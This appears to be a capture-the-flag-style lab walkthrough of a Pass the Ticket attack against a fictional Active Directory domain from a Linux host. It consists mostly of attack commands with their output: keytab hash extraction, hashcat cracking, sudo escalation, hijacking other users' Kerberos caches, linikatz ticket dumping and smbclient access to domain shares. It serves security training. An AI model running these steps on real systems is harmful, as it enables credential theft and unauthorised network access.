## Pass the Ticket (PtT) from Linux

1. connect to the target machine using ssh.

```
ssh david@inlanefreight.htb@$target_ip -p 2222
```

output:
```
david@inlanefreight.htb@linux01:~$ 
```

2. list `david`'s home directory.

```
david@inlanefreight.htb@linux01:~$ ls
```

output:
```
flag.txt
```

3. read `flag.txt`.

```
david@inlanefreight.htb@linux01:~$ cat flag.txt
```

4. identify which groups are allowed to access the local system resources.

```
david@inlanefreight.htb@linux01:~$ realm list | grep -i 'permitted-groups'
```

5. search for files in the root directory that has "keytab" in its name.

```
david@inlanefreight.htb@linux01:~$ find / -name '*keytab*' -ls 2>/dev/null
```

6. use [keytabextract.py](https://github.com/sosdave/KeyTabExtract/blob/master/keytabextract.py) to extract the hashes of the keytab file found.

```
david@inlanefreight.htb@linux01:~$ python3 /opt/keytabextract.py /opt/specialfiles/carlos.keytab
```

output:
```
[*] RC4-HMAC Encryption detected. Will attempt to extract NTLM hash.
[*] AES256-CTS-HMAC-SHA1 key found. Will attempt hash extraction.
[*] AES128-CTS-HMAC-SHA1 hash discovered. Will attempt hash extraction.
[+] Keytab File successfully imported.
        REALM : INLANEFREIGHT.HTB
        SERVICE PRINCIPAL : carlos/
        NTLM HASH : a738f92b3c08b424ec2d99589a9cce60
        AES-256 HASH : 42ff0baa586963d9010584eb9590595e8cd47c489e25e82aae69b1de2943007f
        AES-128 HASH : fa74d5abf4061baa1d4ff8485d1261c4
```

7. crack the ntlm hash using hashcat.

```
hashcat -m 1000 a738f92b3c08b424ec2d99589a9cce60 /usr/share/wordlists/rockyou.txt
```

output:
```
a738f92b3c08b424ec2d99589a9cce60:Password5
```

`-m 1000` - ntlm hash mode.

8. connect to the target machine using ssh as `carlos@inlanefreight.htb`.

```
ssh carlos@inlanefreight.htb@$target_ip -p 2222
```

output:
```
carlos@inlanefreight.htb@linux01:~$ 
```

9. list `carlos`' home directory.

```
carlos@inlanefreight.htb@linux01:~$ ls
```

output:
```
flag.txt  script-test-results.txt
```

10. read `flag.txt`.

```
carlos@inlanefreight.htb@linux01:~$ cat flag.txt
```

11. list cron jobs for `carlos`.

```
carlos@inlanefreight.htb@linux01:~$ crontab -l
```

output:
```
# Edit this file to introduce tasks to be run by cron.
# 
# Each task to run has to be defined through a single line
# indicating with different fields when the task will be run
# and what command to run for the task
# 
# To define the time you can provide concrete values for
# minute (m), hour (h), day of month (dom), month (mon),
# and day of week (dow) or use '*' in these fields (for 'any').
# 
# Notice that tasks will be started based on the cron's system
# daemon's notion of time and timezones.
# 
# Output of the crontab jobs (including errors) is sent through
# email to the user the crontab file belongs to (unless redirected).
# 
# For example, you can run a backup of all your user accounts
# at 5 a.m every week with:
# 0 5 * * 1 tar -zcf /var/backups/home.tgz /home/
# 
# For more information see the manual pages of crontab(5) and cron(8)
# 
# m h  dom mon dow   command
*/5 * * * * /home/carlos@inlanefreight.htb/.scripts/kerberos_script_test.sh
```

12. list `/home/carlos@inlanefreight.htb/.scripts`.

```
carlos@inlanefreight.htb@linux01:~$ ls /home/carlos@inlanefreight.htb/.scripts
```

output:
```
john.keytab              svc_workstations._all.kt
kerberos_script_test.sh  svc_workstations.kt
```

13. use [keytabextract.py](https://github.com/sosdave/KeyTabExtract/blob/master/keytabextract.py) to extract the hashes of `svc_workstations.kt`.

```
carlos@inlanefreight.htb@linux01:~$ python3 /opt/keytabextract.py ~/.scripts/svc_workstations.kt
```

output:
```
[!] No RC4-HMAC located. Unable to extract NTLM hashes.
[*] AES256-CTS-HMAC-SHA1 key found. Will attempt hash extraction.
[!] Unable to identify any AES128-CTS-HMAC-SHA1 hashes.
[+] Keytab File successfully imported.
        REALM : INLANEFREIGHT.HTB
        SERVICE PRINCIPAL : svc_workstations/
        AES-256 HASH : 0c91040d4d05092a3d545bbf76237b3794c456ac42c8d577753d64283889da6d
```

failed to extract ntlm hash.

14. use [keytabextract.py](https://github.com/sosdave/KeyTabExtract/blob/master/keytabextract.py) to extract the hashes of `svc_workstations._all.kt`.

```
carlos@inlanefreight.htb@linux01:~$ python3 /opt/keytabextract.py ~/.scripts/svc_workstations._all.kt
```

output:
```
[*] RC4-HMAC Encryption detected. Will attempt to extract NTLM hash.
[*] AES256-CTS-HMAC-SHA1 key found. Will attempt hash extraction.
[*] AES128-CTS-HMAC-SHA1 hash discovered. Will attempt hash extraction.
[+] Keytab File successfully imported.
        REALM : INLANEFREIGHT.HTB
        SERVICE PRINCIPAL : svc_workstations/
        NTLM HASH : 7247e8d4387e76996ff3f18a34316fdd
        AES-256 HASH : 0c91040d4d05092a3d545bbf76237b3794c456ac42c8d577753d64283889da6d
        AES-128 HASH : 3a7e52143531408f39101187acc80677
```

15. crack the ntlm hash using hashcat.

```
hashcat -m 1000 7247e8d4387e76996ff3f18a34316fdd /usr/share/wordlists/rockyou.txt
```

output:
```
7247e8d4387e76996ff3f18a34316fdd:Password4
```

16. log in as `svc_workstations`.

```
carlos@inlanefreight.htb@linux01:~$ su - svc_workstations@inlanefreight.htb
```

output:
```
...
Password: 
svc_workstations@inlanefreight.htb@linux01:~$ 
```

17. check `svc_workstations`' sudo privileges.

```
svc_workstations@inlanefreight.htb@linux01:~$ sudo -l
```

output:
```
[sudo] password for svc_workstations@inlanefreight.htb: 
Matching Defaults entries for svc_workstations@inlanefreight.htb on linux01:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User svc_workstations@inlanefreight.htb may run the following commands on linux01:
    (ALL) ALL
```

18. change user to `root`.

```
svc_workstations@inlanefreight.htb@linux01:~$ sudo su
```

output:
```
root@linux01:/home/svc_workstations@inlanefreight.htb# 
```

19. read `/root/flag.txt`.

```
root@linux01:/home/svc_workstations@inlanefreight.htb# cat /root/flag.txt
```

20. check `/tmp`.

```
root@linux01:/home/svc_workstations@inlanefreight.htb# ls -lh /tmp
```

output:
```
total 52K
-rw------- 1 julio@inlanefreight.htb            domain users@inlanefreight.htb 1.4K Dec 16 00:50 krb5cc_647401106_HRJDux
-rw------- 1 julio@inlanefreight.htb            domain users@inlanefreight.htb 1.4K Dec 16 00:50 krb5cc_647401106_V6P6xr
-rw------- 1 david@inlanefreight.htb            domain users@inlanefreight.htb 1.4K Dec 15 23:44 krb5cc_647401107_N90SiD
-rw------- 1 john@inlanefreight.htb             domain users@inlanefreight.htb 1.4K Dec 16 00:34 krb5cc_647401108_ZeJ3kR
-rw------- 1 svc_workstations@inlanefreight.htb domain users@inlanefreight.htb 1.5K Dec 16 00:50 krb5cc_647401109_mSFqfg
-rw------- 1 carlos@inlanefreight.htb           domain users@inlanefreight.htb 3.2K Dec 16 00:52 krb5cc_647402606
-rw------- 1 carlos@inlanefreight.htb           domain users@inlanefreight.htb 1.4K Dec 16 00:44 krb5cc_647402606_91JyEJ
drwx------ 3 root                               root                           4.0K Dec 15 23:22 snap.lxd
drwx------ 3 root                               root                           4.0K Dec 15 23:22 systemd-private-2622ebe0fb8a40388828a46455570659-ModemManager.service-XKPWRh
drwx------ 3 root                               root                           4.0K Dec 15 23:22 systemd-private-2622ebe0fb8a40388828a46455570659-systemd-logind.service-EAzEWh
drwx------ 3 root                               root                           4.0K Dec 15 23:22 systemd-private-2622ebe0fb8a40388828a46455570659-systemd-resolved.service-4oH9Ye
drwx------ 3 root                               root                           4.0K Dec 15 23:22 systemd-private-2622ebe0fb8a40388828a46455570659-systemd-timesyncd.service-kH7hlg
drwx------ 2 root                               root                           4.0K Dec 15 23:22 vmware-root_698-2730496923
```

21. import `julio`'s ccache file.

```
root@linux01:/home/svc_workstations@inlanefreight.htb# export KRB5CCNAME=/tmp/krb5cc_647401106_lBWENw
```

note: the ccache might change in `/tmp` (move it outside).

22. download `julio.txt` from the domain share folder `\\DC01\julio`.

```
root@linux01:/home/svc_workstations@inlanefreight.htb# smbclient //dc01/julio -k -c 'get julio.txt' -no-pass
```

`-k` - authenticate with kerberos.

`-c` - run command non-interactively and exit.

`-no-pass` - don't prompt or send a password.

23. read `julio.txt`.

```
root@linux01:/home/svc_workstations@inlanefreight.htb# cat julio.txt
```

24. extract kerberos tickets using [linikatz](https://github.com/CiscoCXSecurity/linikatz).

```
root@linux01:/home/svc_workstations@inlanefreight.htb# /opt/linikatz.sh
```

output:
```
 _ _       _ _         _
| (_)_ __ (_) | ____ _| |_ ____
| | | '_ \| | |/ / _` | __|_  /
| | | | | | |   < (_| | |_ / /
|_|_|_| |_|_|_|\_\__,_|\__/___|

             =[ @timb_machine ]=

I: [freeipa-check] FreeIPA AD configuration
-rw-r--r-- 1 root root 959 Mar  4  2020 /etc/pki/fwupd/GPG-KEY-Linux-Vendor-Firmware-Service
-rw-r--r-- 1 root root 2169 Mar  4  2020 /etc/pki/fwupd/GPG-KEY-Linux-Foundation-Firmware
-rw-r--r-- 1 root root 1702 Mar  4  2020 /etc/pki/fwupd/GPG-KEY-Hughski-Limited
-rw-r--r-- 1 root root 1679 Mar  4  2020 /etc/pki/fwupd/LVFS-CA.pem
-rw-r--r-- 1 root root 2169 Mar  4  2020 /etc/pki/fwupd-metadata/GPG-KEY-Linux-Foundation-Metadata
-rw-r--r-- 1 root root 959 Mar  4  2020 /etc/pki/fwupd-metadata/GPG-KEY-Linux-Vendor-Firmware-Service
-rw-r--r-- 1 root root 1679 Mar  4  2020 /etc/pki/fwupd-metadata/LVFS-CA.pem
I: [sss-check] SSS AD configuration
-rw------- 1 root root 1609728 Dec 16 01:19 /var/lib/sss/db/timestamps_inlanefreight.htb.ldb
-rw------- 1 root root 1286144 Dec 15 23:22 /var/lib/sss/db/config.ldb
-rw------- 1 root root 4154 Dec 16 01:15 /var/lib/sss/db/ccache_INLANEFREIGHT.HTB
-rw------- 1 root root 1609728 Dec 16 01:19 /var/lib/sss/db/cache_inlanefreight.htb.ldb
-rw------- 1 root root 1286144 Oct  4  2022 /var/lib/sss/db/sssd.ldb
-rw-rw-r-- 1 root root 10406312 Dec 16 01:19 /var/lib/sss/mc/initgroups
-rw-rw-r-- 1 root root 6406312 Dec 16 01:15 /var/lib/sss/mc/group
-rw-rw-r-- 1 root root 8406312 Dec 16 01:18 /var/lib/sss/mc/passwd
-rw-r--r-- 1 root root 113 Dec 15 23:22 /var/lib/sss/pubconf/krb5.include.d/localauth_plugin
-rw-r--r-- 1 root root 40 Dec 15 23:22 /var/lib/sss/pubconf/krb5.include.d/krb5_libdefaults
-rw-r--r-- 1 root root 15 Dec 15 23:22 /var/lib/sss/pubconf/krb5.include.d/domain_realm_inlanefreight_htb
-rw-r--r-- 1 root root 12 Dec 16 01:19 /var/lib/sss/pubconf/kdcinfo.INLANEFREIGHT.HTB
-rw------- 1 root root 504 Oct  6  2022 /etc/sssd/sssd.conf
I: [vintella-check] VAS AD configuration
I: [pbis-check] PBIS AD configuration
I: [samba-check] Samba configuration
-rw-r--r-- 1 root root 8942 Oct  4  2022 /etc/samba/smb.conf
-rw-r--r-- 1 root root 8 Jul 18  2022 /etc/samba/gdbcommands
I: [kerberos-check] Kerberos configuration
-rw-r--r-- 1 root root 2800 Dec 15 23:22 /etc/krb5.conf
-rw------- 1 root root 2694 Dec 15 23:35 /etc/krb5.keytab
-rw------- 1 julio@inlanefreight.htb domain users@inlanefreight.htb 1414 Dec 16 01:15 /tmp/krb5cc_647401106_BYHNf5
-rw------- 1 julio@inlanefreight.htb domain users@inlanefreight.htb 1406 Dec 16 01:15 /tmp/krb5cc_647401106_HRJDux
-rw------- 1 david@inlanefreight.htb domain users@inlanefreight.htb 1406 Dec 15 23:44 /tmp/krb5cc_647401107_N90SiD
-rw------- 1 john@inlanefreight.htb domain users@inlanefreight.htb 1395 Dec 16 00:34 /tmp/krb5cc_647401108_ZeJ3kR
-rw------- 1 svc_workstations@inlanefreight.htb domain users@inlanefreight.htb 1535 Dec 16 01:19 /tmp/krb5cc_647401109_xBtK17
-rw------- 1 carlos@inlanefreight.htb domain users@inlanefreight.htb 3175 Dec 16 01:17 /tmp/krb5cc_647402606
-rw------- 1 carlos@inlanefreight.htb domain users@inlanefreight.htb 1433 Dec 16 00:44 /tmp/krb5cc_647402606_91JyEJ
I: [samba-check] Samba machine secrets
I: [samba-check] Samba hashes
I: [check] Cached hashes
I: [sss-check] SSS hashes
/opt/linikatz.sh: line 349: tdbdump: command not found
I: [check] Machine Kerberos tickets
I: [sss-check] SSS ticket list
Ticket cache: FILE:/var/lib/sss/db/ccache_INLANEFREIGHT.HTB
Default principal: LINUX01$@INLANEFREIGHT.HTB

Valid starting       Expires              Service principal
12/16/2026 01:14:23  12/16/2026 11:14:23  krbtgt/INLANEFREIGHT.HTB@INLANEFREIGHT.HTB
        renew until 12/17/2026 01:14:23, Flags: RIA
        Etype (skey, tkt): aes256-cts-hmac-sha1-96, aes256-cts-hmac-sha1-96 , AD types: 
12/16/2026 01:14:23  12/16/2026 11:14:23  ldap/dc01.inlanefreight.htb@
        renew until 12/17/2026 01:14:23, Flags: RAO
        Etype (skey, tkt): aes256-cts-hmac-sha1-96, aes256-cts-hmac-sha1-96 , AD types: 
12/16/2026 01:14:23  12/16/2026 11:14:23  ldap/dc01.inlanefreight.htb@INLANEFREIGHT.HTB
        renew until 12/17/2026 01:14:23, Flags: RAO
        Etype (skey, tkt): aes256-cts-hmac-sha1-96, aes256-cts-hmac-sha1-96 , AD types: 
I: [kerberos-check] User Kerberos tickets
Ticket cache: FILE:/tmp/krb5cc_647401106_BYHNf5
Default principal: julio@INLANEFREIGHT.HTB

Valid starting       Expires              Service principal
12/16/2026 01:14:23  12/16/2026 11:14:23  krbtgt/INLANEFREIGHT.HTB@INLANEFREIGHT.HTB
        renew until 12/17/2026 01:14:23, Flags: FPRIA
        Etype (skey, tkt): aes256-cts-hmac-sha1-96, aes256-cts-hmac-sha1-96 , AD types: 
Ticket cache: FILE:/tmp/krb5cc_647401106_HRJDux
Default principal: julio@INLANEFREIGHT.HTB

Valid starting       Expires              Service principal
10/07/2022 11:32:01  10/07/2022 21:32:01  krbtgt/INLANEFREIGHT.HTB@INLANEFREIGHT.HTB
        renew until 10/08/2022 11:32:01, Flags: FPRIA
        Etype (skey, tkt): aes256-cts-hmac-sha1-96, aes256-cts-hmac-sha1-96 , AD types: 
Ticket cache: FILE:/tmp/krb5cc_647401107_N90SiD
Default principal: david@INLANEFREIGHT.HTB

Valid starting       Expires              Service principal
12/15/2026 23:43:30  12/16/2026 09:43:30  krbtgt/INLANEFREIGHT.HTB@INLANEFREIGHT.HTB
        renew until 12/16/2026 23:43:30, Flags: FPRIA
        Etype (skey, tkt): aes256-cts-hmac-sha1-96, aes256-cts-hmac-sha1-96 , AD types: 
Ticket cache: FILE:/tmp/krb5cc_647401108_ZeJ3kR
Default principal: john@INLANEFREIGHT.HTB

Valid starting       Expires              Service principal
12/16/2026 00:33:59  12/16/2026 10:33:59  krbtgt/INLANEFREIGHT.HTB@INLANEFREIGHT.HTB
        renew until 12/17/2026 00:33:59, Flags: FPRIA
        Etype (skey, tkt): aes256-cts-hmac-sha1-96, aes256-cts-hmac-sha1-96 , AD types: 
Ticket cache: FILE:/tmp/krb5cc_647401109_xBtK17
Default principal: svc_workstations@INLANEFREIGHT.HTB

Valid starting       Expires              Service principal
12/16/2026 01:18:32  12/16/2026 11:18:32  krbtgt/INLANEFREIGHT.HTB@INLANEFREIGHT.HTB
        renew until 12/17/2026 01:18:32, Flags: FPRIA
        Etype (skey, tkt): aes256-cts-hmac-sha1-96, aes256-cts-hmac-sha1-96 , AD types: 
Ticket cache: FILE:/tmp/krb5cc_647402606
Default principal: svc_workstations@INLANEFREIGHT.HTB

Valid starting       Expires              Service principal
12/16/2026 01:14:23  12/16/2026 11:14:23  krbtgt/INLANEFREIGHT.HTB@INLANEFREIGHT.HTB
        renew until 12/17/2026 01:14:23, Flags: FPRIA
        Etype (skey, tkt): aes256-cts-hmac-sha1-96, aes256-cts-hmac-sha1-96 , AD types: 
12/16/2026 01:16:55  12/16/2026 11:14:23  cifs/dc01.inlanefreight.htb@INLANEFREIGHT.HTB
        Flags: AO, Etype (skey, tkt): aes256-cts-hmac-sha1-96, aes256-cts-hmac-sha1-96 , AD types: 
Ticket cache: FILE:/tmp/krb5cc_647402606_91JyEJ
Default principal: carlos@INLANEFREIGHT.HTB

Valid starting       Expires              Service principal
12/16/2026 00:43:35  12/16/2026 10:43:35  krbtgt/INLANEFREIGHT.HTB@INLANEFREIGHT.HTB
        renew until 12/17/2026 00:43:35, Flags: FPRIA
        Etype (skey, tkt): aes256-cts-hmac-sha1-96, aes256-cts-hmac-sha1-96 , AD types: 
I: [check] KCM Kerberos tickets
```

25. import `LINUX01$`'s ccache.

```
root@linux01:/home/svc_workstations@inlanefreight.htb# export KRB5CCNAME="/var/lib/sss/db/ccache_INLANEFREIGHT.HTB"
```

26. list `\\DC01\linux01`'s contents.

```
root@linux01:/home/svc_workstations@inlanefreight.htb# smbclient //dc01/linux01 -k -c 'ls' -no-pass
  .                                   D        0  Wed Oct  5 14:17:02 2022
  ..                                  D        0  Wed Oct  5 14:17:02 2022
  flag.txt                            A       52  Wed Oct  5 14:17:02 2022
```

27. download `flag.txt` from the domain share folder `\\DC01\linux01`.

```
root@linux01:/home/svc_workstations@inlanefreight.htb# smbclient //dc01/linux01 -k -c 'get flag.txt' -no-pass
```

28. read `flag.txt`.

```
root@linux01:/home/svc_workstations@inlanefreight.htb# cat flag.txt
```